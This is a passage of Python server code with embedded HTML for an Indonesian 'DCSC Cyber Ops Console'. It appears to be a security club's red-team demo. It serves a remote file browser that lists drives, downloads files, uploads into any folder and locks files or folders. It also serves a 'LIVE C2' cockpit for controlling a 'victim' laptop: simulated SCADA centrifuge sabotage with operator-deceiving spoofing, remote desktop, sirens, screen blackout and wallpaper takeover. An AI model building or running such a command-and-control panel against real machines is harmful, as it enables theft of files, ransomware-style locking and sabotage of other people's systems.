                        break
                    parent = nxt
                if parent and os.path.isdir(parent) and not _path_has_locked_component(parent):
                    requested_path = parent
                else:
                    requested_path = roots[0]["path"] if roots else BASE_DIR

            current_target_dir = os.path.abspath(requested_path)

            items = []
            dir_error = pre_dir_error
            try:
                for entry in sorted(os.listdir(current_target_dir)):
                    if entry.startswith("$") or entry in ["System Volume Information", "hiberfil.sys", "pagefile.sys", "swapfile.sys"]:
                        continue
                    full_p = os.path.join(current_target_dir, entry)
                    try:
                        is_d = os.path.isdir(full_p)
                        sz = format_size(os.path.getsize(full_p)) if not is_d else "Folder"
                        items.append({
                            "name": entry,
                            "is_dir": is_d,
                            "full_path": full_p,
                            "size": sz
                        })
                    except (PermissionError, OSError):
                        pass
            except PermissionError:
                dir_error = '<div class="alert-err">⚠️ Akses Ditolak: Folder ini dilindungi oleh Administrator Windows.</div>'
            except Exception as e:
                dir_error = f'<div class="alert-err">⚠️ Gagal membaca folder: {e}</div>'

            uploaded_alert = ""
            if "uploaded" in params:
                uploaded_alert = '<div class="alert-success">✔ File Berhasil Disimpan ke Laptop Ini!</div>'

            drive_pills = ""
            for r in roots:
                is_active = (current_target_dir == os.path.abspath(r["path"])) or current_target_dir.startswith(r["path"])
                active_cls = "drive-active" if is_active else "drive-inactive"
                drive_pills += f'<a href="/nas?path={urllib.parse.quote(r["path"])}" class="drive-btn {active_cls}">💾 {r["label"]}</a>'

            rows_html = ""
            for it in items:
                if it["is_dir"]:
                    dir_locked = it["name"].endswith(LOCKED_DIR_EXT)
                    dir_lock_badge = ' <span style="background:#7f1d1d; color:#fca5a5; font-size:10px; padding:2px 6px; border-radius:4px; font-weight:800;">TERKUNCI</span>' if dir_locked else ""
                    dir_lock_btn = (
                        f'<button onclick="toggleFolderLock(\'unlock\', \'{urllib.parse.quote(it["full_path"])}\')" class="btn-action" style="background:#d97706; cursor:pointer; border:none;">🔓 Buka Kunci</button>'
                        if dir_locked else
                        f'<button onclick="toggleFolderLock(\'lock\', \'{urllib.parse.quote(it["full_path"])}\')" class="btn-action" style="background:#dc2626; cursor:pointer; border:none;">🔒 Kunci</button>'
                    )
                    dir_name_html = (
                        f'<span class="folder-link" style="cursor:not-allowed;">{it["name"]}</span>'
                        if dir_locked else
                        f'<a href="/nas?path={urllib.parse.quote(it["full_path"])}" class="folder-link">{it["name"]}</a>'
                    )
                    open_btn = "" if dir_locked else f'<a href="/nas?path={urllib.parse.quote(it["full_path"])}" class="btn-action btn-open">Buka ➔</a>'
                    rows_html += f"""
                    <div class="file-row" style="{'border-color:#7f1d1d; background:#1c0b0b;' if dir_locked else ''}">
                      <div class="file-name"><span class="icon">{'🔒' if dir_locked else '📁'}</span> {dir_name_html}{dir_lock_badge}</div>
                      <div class="file-size">{it['size']}</div>
                      <div style="display:flex; gap:6px; align-items:center; flex-wrap:wrap; justify-content:flex-end;">
                        {open_btn}
                        {dir_lock_btn}
                      </div>
                    </div>
                    """
                else:
                    is_locked = it["name"].endswith(LOCKED_EXT)
                    ext = os.path.splitext(it["name"])[1].lower()
                    icon = "🔒" if is_locked else "📄"
                    extra_action = ""
                    if not is_locked:
                        if ext in [".pdf"]: icon = "📕"
                        elif ext in [".pptx", ".ppt"]: icon = "📊"
                        elif ext in [".docx", ".doc"]: icon = "📝"
                        elif ext in [".png", ".jpg", ".jpeg", ".bmp", ".webp"]:
                            icon = "🖼️"
                            extra_action = f"""
                        <button onclick="sendNasImg('show', '{urllib.parse.quote(it['full_path'])}')" class="btn-action" style="background:#0284c7; cursor:pointer; border:none;" title="Tampilkan di Layar Laptop">👁️ Tampil</button>
                        <button onclick="sendNasImg('wallpaper', '{urllib.parse.quote(it['full_path'])}')" class="btn-action" style="background:#16a34a; cursor:pointer; border:none;" title="Jadikan Wallpaper Desktop">🎨 Wallpaper</button>
                        """
                        elif ext in [".py", ".bat", ".sh", ".exe"]: icon = "⚙️"
                        elif ext in [".zip", ".rar", ".iso"]: icon = "📦"

                    lock_badge = ' <span style="background:#7f1d1d; color:#fca5a5; font-size:10px; padding:2px 6px; border-radius:4px; font-weight:800;">TERKUNCI</span>' if is_locked else ""
                    lock_btn = (
                        f'<button onclick="toggleFileLock(\'unlock\', \'{urllib.parse.quote(it["full_path"])}\')" class="btn-action" style="background:#d97706; cursor:pointer; border:none;">🔓 Buka Kunci</button>'
                        if is_locked else
                        f'<button onclick="toggleFileLock(\'lock\', \'{urllib.parse.quote(it["full_path"])}\')" class="btn-action" style="background:#dc2626; cursor:pointer; border:none;">🔒 Kunci</button>'
                    )
                    dl_btn = (
                        '<span class="btn-action" style="background:#374151; color:#9ca3af; cursor:not-allowed;">🚫 Terkunci</span>'
                        if is_locked else
                        f'<a href="/nas/download?f={urllib.parse.quote(it["full_path"])}" class="btn-action btn-dl">⬇ Unduh</a>'
                    )

                    rows_html += f"""
                    <div class="file-row" style="{'border-color:#7f1d1d; background:#1c0b0b;' if is_locked else ''}">
                      <div class="file-name"><span class="icon">{icon}</span> {it['name']}{lock_badge}</div>
                      <div class="file-size">{it['size']}</div>
                      <div style="display:flex; gap:6px; align-items:center; flex-wrap:wrap; justify-content:flex-end;">
                        {extra_action}
                        {lock_btn}
                        {dl_btn}
                      </div>
                    </div>
                    """

            parent_dir = os.path.dirname(current_target_dir)
            back_btn = ""
            if parent_dir and parent_dir != current_target_dir and os.path.exists(parent_dir):
                back_btn = f'<a href="/nas?path={urllib.parse.quote(parent_dir)}" class="btn-back">⬅ Kembali ke Folder Atas</a>'

            nas_html = f"""<!DOCTYPE html>
<html lang="id">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
  <title>DCSC Cyber Ops Console &mdash; NAS Dadakan</title>
  <style>
    :root {{
      --bg-base: #050a14;
      --bg-panel: #0b1220;
      --bg-elevated: #111a2e;
      --border-subtle: rgba(56, 189, 248, 0.16);
      --border-strong: rgba(56, 189, 248, 0.4);
      --accent: #38bdf8;
      --accent-deep: #0284c7;
      --text-primary: #f8fafc;
      --text-muted: #94a3b8;
    }}
    * {{ box-sizing: border-box; margin: 0; padding: 0; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }}
    body {{ background: radial-gradient(circle at top right, #0c1b36 0%, var(--bg-base) 55%); color: var(--text-primary); padding: 14px; display: flex; flex-direction: column; align-items: center; min-height: 100vh; }}
    .container {{ width: 100%; max-width: 560px; }}

    .topbar {{ display: flex; flex-direction: column; gap: 10px; margin-bottom: 14px; padding: 12px 14px; background: var(--bg-panel); border: 1px solid var(--border-subtle); border-radius: 14px; }}
    .brand-wrap {{ display: flex; align-items: center; justify-content: space-between; gap: 10px; }}
    .brand-left {{ display: flex; align-items: center; gap: 10px; min-width: 0; }}
    .brand-logo {{ width: 40px; height: 40px; border-radius: 9px; background: #f8fafc; padding: 3px; object-fit: contain; flex-shrink: 0; box-shadow: 0 2px 10px rgba(56, 189, 248, 0.25); }}
    .brand-title {{ font-size: 15px; font-weight: 900; letter-spacing: 0.03em; color: var(--text-primary); white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }}
    .brand-title span {{ color: var(--accent); }}
    .brand-sub {{ font-size: 11px; color: var(--text-muted); margin-top: 1px; }}
    .live-pill {{ display: inline-flex; align-items: center; gap: 6px; padding: 4px 10px; border-radius: 999px; background: rgba(16, 185, 129, 0.12); border: 1px solid rgba(16, 185, 129, 0.35); color: #34d399; font-size: 11px; font-weight: 800; flex-shrink: 0; }}
    .live-dot {{ width: 7px; height: 7px; border-radius: 50%; background: #10b981; animation: pulse-dot 1.4s infinite; }}
    @keyframes pulse-dot {{ 0%, 100% {{ opacity: 1; }} 50% {{ opacity: 0.35; }} }}

    .top-nav {{ display: flex; gap: 8px; width: 100%; }}
    .tab-btn {{ flex: 1; text-align: center; padding: 9px 10px; border-radius: 10px; font-weight: 800; font-size: 12px; text-decoration: none; color: #fff; transition: background 0.15s ease; }}
    .tab-active {{ background: linear-gradient(135deg, var(--accent-deep), #0369a1); box-shadow: 0 4px 12px rgba(2, 132, 199, 0.35); }}
    .tab-inactive {{ background: var(--bg-elevated); color: var(--text-muted); border: 1px solid rgba(148, 163, 184, 0.12); }}
    .tab-inactive:hover {{ color: #fff; border-color: var(--border-strong); }}

    .nas-grid {{ display: grid; grid-template-columns: 1fr; gap: 14px; align-items: start; }}
    .col-stack {{ display: flex; flex-direction: column; gap: 14px; min-width: 0; }}

    .drives-bar {{ display: flex; flex-wrap: wrap; gap: 8px; width: 100%; }}
    .drive-btn {{ padding: 8px 13px; border-radius: 8px; font-size: 12px; font-weight: 800; text-decoration: none; color: #fff; display: flex; align-items: center; gap: 6px; }}
    .drive-active {{ background: #0369a1; border: 1.5px solid #38bdf8; }}
    .drive-inactive {{ background: var(--bg-elevated); border: 1px solid #334155; color: #cbd5e1; }}

    .card {{ background: var(--bg-panel); border: 1px solid var(--border-subtle); border-radius: 14px; padding: 16px; box-shadow: 0 10px 25px rgba(0, 0, 0, 0.45); }}
    .card-title {{ font-size: 12.5px; font-weight: 900; color: var(--accent); text-transform: uppercase; margin-bottom: 10px; letter-spacing: 0.05em; display: flex; align-items: center; gap: 8px; }}

    .upload-box {{ display: flex; flex-direction: column; gap: 10px; }}
    input[type="file"] {{ background: #050a14; border: 1px dashed #38bdf8; padding: 11px; border-radius: 8px; color: #cbd5e1; font-size: 12.5px; width: 100%; }}
    .btn-upload {{ background: linear-gradient(135deg, #16a34a, #15803d); color: #fff; border: none; padding: 11px; border-radius: 8px; font-weight: 800; font-size: 13px; cursor: pointer; text-align: center; }}
    .btn-upload:active {{ transform: scale(0.98); }}

    .alert-success {{ background: rgba(22, 163, 74, 0.2); border: 1px solid #16a34a; color: #86efac; padding: 10px; border-radius: 8px; font-size: 12.5px; text-align: center; }}
    .alert-err {{ background: rgba(220, 38, 38, 0.2); border: 1px solid #ef4444; color: #fca5a5; padding: 10px; border-radius: 8px; font-size: 12.5px; }}

    .file-list {{ display: flex; flex-direction: column; gap: 8px; max-height: 480px; overflow-y: auto; padding-right: 4px; }}
    .file-row {{ display: flex; justify-content: space-between; align-items: center; gap: 8px; background: var(--bg-elevated); border: 1px solid #1e293b; border-radius: 8px; padding: 9px 12px; }}
    .file-name {{ font-size: 13px; font-weight: 700; color: #e2e8f0; display: flex; align-items: center; gap: 8px; word-break: break-all; flex: 1; min-width: 0; }}
    .folder-link {{ color: #38bdf8; text-decoration: none; }}
    .file-size {{ font-size: 11px; color: #94a3af; font-family: ui-monospace, SFMono-Regular, Menlo, monospace; margin: 0 8px; min-width: 60px; text-align: right; }}
    .btn-action {{ font-size: 11px; font-weight: 800; padding: 5px 10px; border-radius: 6px; text-decoration: none; color: #fff; text-align: center; white-space: nowrap; }}
    .btn-open {{ background: #0284c7; }}
    .btn-dl {{ background: #059669; }}
    .btn-back {{ display: inline-block; background: #334155; color: #fff; font-size: 12px; font-weight: 700; padding: 6px 14px; border-radius: 6px; text-decoration: none; margin-bottom: 10px; }}

    .curr-dir {{ font-size: 12px; font-family: ui-monospace, SFMono-Regular, Menlo, monospace; color: #38bdf8; margin-bottom: 10px; word-break: break-all; background: #050a14; padding: 8px 12px; border-radius: 6px; border: 1px solid #1e293b; }}

    @media (min-width: 900px) {{
      body {{ padding: 20px 28px; }}
      .container {{ max-width: 1320px; }}
      .topbar {{ flex-direction: row; align-items: center; justify-content: space-between; padding: 12px 18px; }}
      .top-nav {{ width: auto; min-width: 440px; }}
      .nas-grid {{ grid-template-columns: 380px 1fr; gap: 18px; }}
      .file-list {{ max-height: calc(100vh - 270px); }}
    }}
  </style>
</head>
<body>

<div class="container">
  <div class="topbar">
    <div class="brand-wrap">
      <div class="brand-left">
        <img src="/dcsc_logo.png" alt="DCSC Logo" class="brand-logo">
        <div>
          <div class="brand-title"><span>DCSC</span> CYBER OPS CONSOLE</div>
          <div class="brand-sub">NAS Dadakan &bull; Drive C: / D: File Explorer</div>
        </div>
      </div>
      <div class="live-pill"><span class="live-dot"></span>NAS READY</div>
    </div>

    <div class="top-nav">
      <a href="/" class="tab-btn tab-inactive">⚡ Sabotase SCADA</a>
      <a href="/desktop" class="tab-btn tab-inactive">🖥️ Remote Desktop</a>
      <a href="/nas" class="tab-btn tab-active">📁 NAS Dadakan</a>
    </div>
  </div>

  <div class="nas-grid">
    <!-- KOLOM KIRI: DRIVE & UPLOAD -->
    <div class="col-stack">
      <div class="card">
        <div class="card-title"><span>💾</span> PILIH DRIVE / PARTISI TARGET:</div>
        <div class="drives-bar">
          {drive_pills}
        </div>
      </div>

      {uploaded_alert}
      {dir_error}

      <div class="card">
        <div class="card-title"><span>⬆️</span> UPLOAD FILE KE FOLDER INI:</div>
        <form action="/api/upload" method="post" enctype="multipart/form-data" class="upload-box">
          <input type="hidden" name="target_dir" value="{current_target_dir}">
          <input type="file" name="file" required>
          <button type="submit" class="btn-upload">💾 Simpan File ke Laptop (Folder Saat Ini)</button>
        </form>
      </div>
    </div>

    <!-- KOLOM KANAN: FILE BROWSER -->
    <div class="card">
      <div class="card-title"><span>📂</span> JELAJAHI FILE &amp; FOLDER LAPTOP:</div>
      {back_btn}
      <div class="curr-dir">📁 {current_target_dir}</div>
      <div class="file-list">
        {rows_html if rows_html else '<div style="color:#94a3af; font-size:12px; text-align:center; padding:16px;">(Folder ini kosong atau tidak ada file)</div>'}
      </div>
    </div>
  </div>
</div>

<script>
  function sendNasImg(act, filePath) {{
    if (navigator.vibrate) navigator.vibrate(50);
    fetch('/api/image_action?act=' + act + '&f=' + filePath)
      .then(r => r.json())
      .then(d => {{
        alert(act === 'wallpaper' ? '✔ Wallpaper Windows Berhasil Diganti!' : '✔ Gambar Berhasil Ditampilkan di Layar Laptop / Proyektor!');
      }})
      .catch(e => alert('Gagal memproses gambar.'));
  }}

  function toggleFileLock(act, filePath) {{
    if (navigator.vibrate) navigator.vibrate(60);
    fetch('/api/file_lock?act=' + act + '&f=' + filePath)
      .then(r => r.json())
      .then(d => {{
        if (d.status === 'ok') {{
          alert((act === 'lock' ? '🔒 ' : '🔓 ') + d.message);
          window.location.reload();
        }} else {{
          alert('⚠️ ' + (d.message || 'Gagal memproses kunci file.'));
        }}
      }})
      .catch(e => alert('Gagal menghubungi server untuk kunci/buka file.'));
  }}

  function toggleFolderLock(act, dirPath) {{
    if (navigator.vibrate) navigator.vibrate(60);
    fetch('/api/folder_lock?act=' + act + '&f=' + dirPath)
      .then(r => r.json())
      .then(d => {{
        if (d.status === 'ok') {{
          alert((act === 'lock' ? '🔒 ' : '🔓 ') + d.message);
          window.location.reload();
        }} else {{
          alert('⚠️ ' + (d.message || 'Gagal memproses kunci folder.'));
        }}
      }})
      .catch(e => alert('Gagal menghubungi server untuk kunci/buka folder.'));
  }}
</script>
</body>
</html>
"""
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(nas_html.encode("utf-8"))
            return

        # 5. Main Remote HTML Cockpit for Attacker Smartphone/Laptop (with HARDWARE CONTROLS!)
        html = """<!DOCTYPE html>
<html lang="id">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
  <title>DCSC Cyber Ops Console &mdash; SCADA Remote</title>
  <style>
    :root {
      --bg-base: #050a14;
      --bg-panel: #0b1220;
      --bg-elevated: #111a2e;
      --border-subtle: rgba(56, 189, 248, 0.16);
      --border-strong: rgba(56, 189, 248, 0.4);
      --accent: #38bdf8;
      --accent-deep: #0284c7;
      --text-primary: #f8fafc;
      --text-muted: #94a3b8;
    }
    * { box-sizing: border-box; margin: 0; padding: 0; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }
    body { background: radial-gradient(circle at top right, #0c1b36 0%, var(--bg-base) 55%); color: var(--text-primary); padding: 16px; display: flex; flex-direction: column; align-items: center; min-height: 100vh; }
    .container { width: 100%; max-width: 520px; }

    /* Brand Top Bar */
    .topbar { display: flex; flex-direction: column; gap: 12px; margin-bottom: 16px; padding: 14px 16px; background: var(--bg-panel); border: 1px solid var(--border-subtle); border-radius: 14px; }
    .brand-wrap { display: flex; align-items: center; justify-content: space-between; gap: 12px; }
    .brand-left { display: flex; align-items: center; gap: 12px; min-width: 0; flex: 1; }
    .brand-left > div { min-width: 0; flex: 1; }
    .brand-logo { width: 44px; height: 44px; border-radius: 10px; background: #f8fafc; padding: 4px; object-fit: contain; flex-shrink: 0; box-shadow: 0 2px 10px rgba(56, 189, 248, 0.25); }
    .brand-title { font-size: 14.5px; font-weight: 900; letter-spacing: 0.03em; color: var(--text-primary); white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
    .brand-title span { color: var(--accent); }
    .brand-sub { font-size: 11.5px; color: var(--text-muted); margin-top: 2px; }
    .live-pill { display: inline-flex; align-items: center; gap: 6px; padding: 4px 10px; border-radius: 999px; background: rgba(16, 185, 129, 0.12); border: 1px solid rgba(16, 185, 129, 0.35); color: #34d399; font-size: 11px; font-weight: 800; flex-shrink: 0; }
    .live-dot { width: 7px; height: 7px; border-radius: 50%; background: #10b981; animation: pulse-dot 1.4s infinite; }
    @keyframes pulse-dot { 0%, 100% { opacity: 1; } 50% { opacity: 0.35; } }

    .top-nav { display: flex; gap: 8px; width: 100%; }
    .tab-btn { flex: 1; text-align: center; padding: 10px 12px; border-radius: 10px; font-weight: 800; font-size: 12.5px; text-decoration: none; color: #fff; transition: background 0.15s ease, transform 0.1s ease; }
    .tab-active { background: linear-gradient(135deg, var(--accent-deep), #0369a1); box-shadow: 0 4px 14px rgba(2, 132, 199, 0.35); }
    .tab-inactive { background: var(--bg-elevated); color: var(--text-muted); border: 1px solid rgba(148, 163, 184, 0.12); }
    .tab-inactive:hover { color: #fff; border-color: var(--border-strong); }

    /* Responsive Dashboard Grid (1 col on HP, 2 cols on PC) */
    .dashboard-grid { display: grid; grid-template-columns: 1fr; gap: 14px; align-items: start; }
    .col-stack { display: flex; flex-direction: column; gap: 14px; min-width: 0; }

    .quick-links { display: grid; grid-template-columns: 1fr; gap: 8px; }
    .btn-nas-cta { display: flex; justify-content: space-between; align-items: center; gap: 10px; background: linear-gradient(135deg, #0284c7, #0f766e); padding: 12px 14px; border-radius: 10px; text-decoration: none; color: #fff; font-weight: 800; font-size: 13px; box-shadow: 0 4px 14px rgba(2, 132, 199, 0.25); transition: transform 0.15s ease, filter 0.15s ease; }
    .btn-nas-cta:hover { filter: brightness(1.08); transform: translateY(-1px); }

    .monitor-card { background: var(--bg-panel); border: 1.5px solid var(--border-strong); border-radius: 14px; padding: 16px; transition: all 0.25s ease; box-shadow: 0 10px 28px rgba(0, 0, 0, 0.45); }
    .mon-header { display: flex; justify-content: space-between; align-items: center; gap: 8px; }
    .badge { background: #dc2626; color: #fff; font-size: 10.5px; font-weight: 800; padding: 3px 10px; border-radius: 20px; letter-spacing: 0.05em; }
    .mon-title { font-size: 11px; font-weight: 800; text-transform: uppercase; letter-spacing: 0.06em; color: var(--text-muted); }
    .mon-val { font-size: 36px; font-weight: 900; color: var(--accent); margin: 6px 0 2px 0; font-family: ui-monospace, SFMono-Regular, Menlo, monospace; font-variant-numeric: tabular-nums; }
    .mon-sub { font-size: 13px; font-weight: 700; color: #e2e8f0; }
    .mon-desc { font-size: 12px; color: #cbd5e1; margin-top: 6px; line-height: 1.45; }

    .stat-row { display: flex; justify-content: space-between; font-size: 12px; margin-top: 6px; }
    .stat-label { color: var(--text-muted); }
    .stat-val { font-weight: 700; font-family: ui-monospace, SFMono-Regular, Menlo, monospace; }

    .hw-card { background: var(--bg-panel); border: 1px solid var(--border-subtle); border-radius: 14px; padding: 14px; }
    .hw-title { font-size: 11.5px; font-weight: 900; color: #fbbf24; text-transform: uppercase; letter-spacing: 0.05em; margin-bottom: 10px; display: flex; align-items: center; gap: 6px; }
    .hw-row { display: grid; grid-template-columns: repeat(3, 1fr); gap: 8px; margin-bottom: 8px; }
    .hw-row:last-child { margin-bottom: 0; }
    .hw-btn { background: var(--bg-elevated); border: 1px solid #334155; color: #f1f5f9; padding: 10px 8px; border-radius: 8px; font-size: 12px; font-weight: 800; cursor: pointer; text-align: center; transition: background 0.15s ease, border-color 0.15s ease, transform 0.1s ease; }
    .hw-btn:hover { border-color: var(--accent); background: #172540; }
    .hw-btn:active { transform: scale(0.97); background: var(--accent-deep); }
    .hw-btn-siren { background: linear-gradient(135deg, #b91c1c, #991b1b); color: #fff; border-color: #ef4444; grid-column: span 3; font-size: 12.5px; }
    .hw-btn-siren-stop { background: linear-gradient(135deg, #ef4444, #b91c1c); color: #fff; border-color: #fca5a5; grid-column: span 3; font-size: 12.5px; animation: pulse-red 0.8s infinite alternate; }
    @keyframes pulse-red { from { opacity: 1; transform: scale(1); } to { opacity: 0.85; transform: scale(0.98); } }

    .section-label { font-size: 11px; font-weight: 800; color: var(--text-muted); text-transform: uppercase; margin-bottom: 10px; letter-spacing: 0.05em; }
    .btn-grid { display: grid; grid-template-columns: 1fr; gap: 9px; width: 100%; }
    .btn { display: flex; justify-content: space-between; align-items: center; padding: 13px 16px; border-radius: 10px; font-weight: 800; font-size: 13.5px; text-decoration: none; color: #fff; border: none; cursor: pointer; transition: transform 0.1s ease, filter 0.15s ease; box-shadow: 0 4px 12px rgba(0, 0, 0, 0.35); }
    .btn:hover { filter: brightness(1.08); }
    .btn:active { transform: scale(0.98); }

    .btn-normal { background: linear-gradient(135deg, #0284c7, #0369a1); }
    .btn-overspeed { background: linear-gradient(135deg, #dc2626, #b91c1c); }
    .btn-underspeed { background: linear-gradient(135deg, #d97706, #b45309); }
    .btn-toggle { background: linear-gradient(135deg, #7c3aed, #6d28d9); }
    .btn-purge { background: linear-gradient(135deg, #16a34a, #15803d); }

    .toast { background: #0f172a; border-left: 4px solid var(--accent); border-radius: 8px; padding: 10px 12px; font-size: 12px; color: var(--accent); font-weight: 700; }
    .log-box { background: var(--bg-panel); border: 1px solid #1e293b; border-radius: 8px; padding: 10px 12px; font-family: ui-monospace, SFMono-Regular, Menlo, monospace; font-size: 11.5px; color: #10b981; line-height: 1.45; word-break: break-word; }

    /* Desktop / PC Wide Layout */
    @media (min-width: 900px) {
      body { padding: 22px 28px; }
      .container { max-width: 1240px; }
      .topbar { flex-direction: row; align-items: center; justify-content: space-between; padding: 14px 20px; }
      .top-nav { width: auto; min-width: 440px; }
      .dashboard-grid { grid-template-columns: 1.05fr 1fr; gap: 18px; }
      .quick-links { grid-template-columns: 1fr 1fr; gap: 10px; }
      .btn-grid { grid-template-columns: 1fr 1fr; }
      .btn-purge { grid-column: span 2; }
    }
  </style>
</head>
<body>

<div class="container">
  <div class="topbar">
    <div class="brand-wrap">
      <div class="brand-left">
        <img src="/dcsc_logo.png" alt="DCSC Logo" class="brand-logo">
        <div>
          <div class="brand-title"><span>DCSC</span> CYBER OPS CONSOLE</div>
          <div class="brand-sub">Darmajaya Cyber Security Club &bull; SCADA Command Deck</div>
        </div>
      </div>
      <div class="live-pill"><span class="live-dot"></span>LIVE C2</div>
    </div>

    <div class="top-nav">
      <a href="/" class="tab-btn tab-active">⚡ Sabotase SCADA</a>
      <a href="/desktop" class="tab-btn tab-inactive">🖥️ Remote Desktop</a>
      <a href="/nas" class="tab-btn tab-inactive">📁 NAS Dadakan</a>
    </div>
  </div>

  <div class="dashboard-grid">
    <!-- KOLOM KIRI: TELEMETRI, SABOTASE & LOG -->
    <div class="col-stack">
      <div class="monitor-card" id="card">
        <div class="mon-header">
          <div class="mon-title">TELEMETRI REALTIME KORBAN</div>
          <span class="badge">DCSC REDOPS</span>
        </div>
        <div class="mon-val" id="disp-hz">1064 Hz</div>
        <div class="mon-sub" id="disp-rpm">63,840 RPM &bull; NORMAL (AMAN)</div>
        <div class="mon-desc" id="disp-desc">Kecepatan putar rotor stabil pada batas aman pabrik.</div>

        <div class="stat-row" style="margin-top: 10px; border-top: 1px solid #1e293b; padding-top: 8px;">
          <span class="stat-label">Beban Resonansi:</span>
          <span class="stat-val" id="disp-stress">100%</span>
        </div>
        <div class="stat-row">
          <span class="stat-label">Sensor MitM Spoofing:</span>
          <span class="stat-val" id="disp-spoof">AKTIF (MENIPU OPERATOR)</span>
        </div>
        <div class="stat-row" style="border-top: 1px solid #1e293b; padding-top: 8px; margin-top: 8px;">
          <span class="stat-label">Layar Korban:</span>
          <span class="stat-val" id="disp-scada" style="color:#22c55e;">HIJAU (NORMAL)</span>
        </div>
      </div>

      <div class="hw-card">
        <div class="section-label">KONTROL SABOTASE SENTRIFUGAL (PROYEKTOR):</div>
        <div class="btn-grid">
          <button class="btn btn-overspeed" onclick="sendAction('overspeed')">
            <span>💥 OVER-SPEED</span>
            <span>1.410 Hz ➔</span>
          </button>
          <button class="btn btn-underspeed" onclick="sendAction('underspeed')">
            <span>⚠️ UNDER-SPEED</span>
            <span>2 Hz ➔</span>
          </button>
          <button class="btn btn-toggle" onclick="sendAction('toggle_spoof')">
            <span>🕵️ KEDOK SCADA</span>
            <span>MitM ➔</span>
          </button>
          <button class="btn btn-normal" onclick="sendAction('normal')">
            <span>🟢 NORMAL</span>
            <span>1.064 Hz ➔</span>
          </button>
          <button class="btn btn-purge" onclick="sendAction('emergency_purge')">
            <span>🛡️ EMERGENCY STOP (PURGE PLC)</span>
            <span>Reset ➔</span>
          </button>
        </div>
      </div>

      <div class="toast" id="toast-msg">⚡ DCSC Console terhubung ke target. Pilih aksi!</div>
      <div class="log-box" id="disp-log">LOG: Sistem standby.</div>
    </div>

    <!-- KOLOM KANAN: HARDWARE, WALLPAPER & AKSES CEPAT -->
    <div class="col-stack">
      <div class="quick-links">
        <a href="/desktop" class="btn-nas-cta" style="background: linear-gradient(135deg, #0284c7, #1e3a8a);">
          <span>🖥️ Remote Desktop &amp; Kursor</span>
          <span>Buka ➔</span>
        </a>
        <a href="/nas" class="btn-nas-cta">
          <span>📁 NAS Drive C: / D:</span>
          <span>Masuk ➔</span>
        </a>
      </div>

      <div class="hw-card">
        <div class="hw-title"><span>🔊</span> KENDALI VOLUME SUARA &amp; SIRINE LAPTOP:</div>
        <div class="hw-row">
          <button class="hw-btn" onclick="sendHw('volume', 'up')">🔊 Vol (+)</button>
          <button class="hw-btn" onclick="sendHw('volume', 'down')">🔉 Vol (-)</button>
          <button class="hw-btn" onclick="sendHw('volume', 'mute')">🔇 Mute</button>
        </div>
        <div class="hw-row">
          <button class="hw-btn" style="grid-column: span 3;" onclick="sendHw('volume', 'max')">📢 Set Volume 100% Maksimal</button>
          <button id="btn-siren" class="hw-btn hw-btn-siren" onclick="toggleSiren()">🚨 BUNYIKAN SIRINE LOOPING (BERBUNYI TERUS)!</button>
          <button id="btn-alert-sound" class="hw-btn hw-btn-siren" style="background: linear-gradient(135deg, #c2410c, #9a3412); border-color: #fb923c;" onclick="toggleAlertSound()">📢 BUNYIKAN ALERT DARURAT NON-STOP (SUARA SIRINE)!</button>
        </div>

        <div class="hw-title" style="margin-top:12px; color:#38bdf8;"><span>☀️</span> KENDALI KECERAHAN LAYAR LAPTOP:</div>
        <div class="hw-row">
          <button class="hw-btn" onclick="sendHw('brightness', '100')">☀️ 100% Terang</button>
          <button class="hw-btn" onclick="sendHw('brightness', '50')">🌓 50% Sedang</button>
          <button class="hw-btn" style="color:#f87171;" onclick="sendHw('brightness', '5')">🌑 5% Blackout!</button>
        </div>
      </div>

      <div class="hw-card" style="border-color: rgba(56, 189, 248, 0.35);">
        <div class="hw-title" style="color: #38bdf8;"><span>🎨</span> KENDALI WALLPAPER &amp; PROYEKTOR:</div>

        <div style="font-size: 11px; font-weight: 800; color: #94a3af; margin-bottom: 6px;">1. GANTI WALLPAPER DESKTOP WINDOWS:</div>
        <div class="hw-row" style="grid-template-columns: 1fr 1fr;">
          <button class="hw-btn" style="background:#450a0a; border-color:#ef4444; color:#fca5a5;" onclick="sendImgAction('wallpaper', 'alert')">🔴 Wallpaper Alert Nuklir</button>
          <button class="hw-btn" style="background:#082f49; border-color:#38bdf8; color:#7dd3fc;" onclick="sendImgAction('wallpaper', 'scada')">🔵 Wallpaper SCADA Blueprint</button>
        </div>

        <div style="font-size: 11px; font-weight: 800; color: #94a3af; margin: 10px 0 6px 0;">2. TAMPILKAN GAMBAR LANGSUNG DI LAYAR PROYEKTOR:</div>
        <div class="hw-row" style="grid-template-columns: 1fr 1fr;">
          <button class="hw-btn" style="background:#1e1b4b; border-color:#818cf8; color:#c7d2fe;" onclick="sendImgAction('show', 'alert')">📺 Buka Alert Nuklir</button>
          <button class="hw-btn" style="background:#064e3b; border-color:#34d399; color:#a7f3d0;" onclick="sendImgAction('show', 'diagram')">📺 Buka Diagram Alur</button>
        </div>

        <div style="font-size: 11px; font-weight: 800; color: #94a3af; margin: 10px 0 6px 0;">3. UPLOAD GAMBAR DARI HP / PC:</div>
        <form action="/api/upload_image" method="post" enctype="multipart/form-data" style="display:flex; flex-direction:column; gap:8px;">
          <input type="file" name="file" accept="image/*" required style="background:#050a14; border:1px dashed #38bdf8; padding:8px; border-radius:6px; color:#cbd5e1; font-size:12px;">
          <div style="display:grid; grid-template-columns: 1fr 1fr; gap:6px;">
            <button type="submit" name="mode" value="show" class="hw-btn" style="background:#0284c7; color:#fff; font-size:11.5px; cursor:pointer;">🖼️ Tampilkan di Layar</button>
            <button type="submit" name="mode" value="wallpaper" class="hw-btn" style="background:#16a34a; color:#fff; font-size:11.5px; cursor:pointer;">💻 Jadikan Wallpaper</button>
          </div>
        </form>
      </div>
    </div>
  </div>
</div>

<script>
  let isSirenOn = false;
  let isAlertSoundOn = false;

  if (window.location.search.includes('img_ok')) {
    document.getElementById('toast-msg').innerText = "✔ Gambar Berhasil Diterapkan ke Laptop!";
  }

  function sendHw(type, val) {
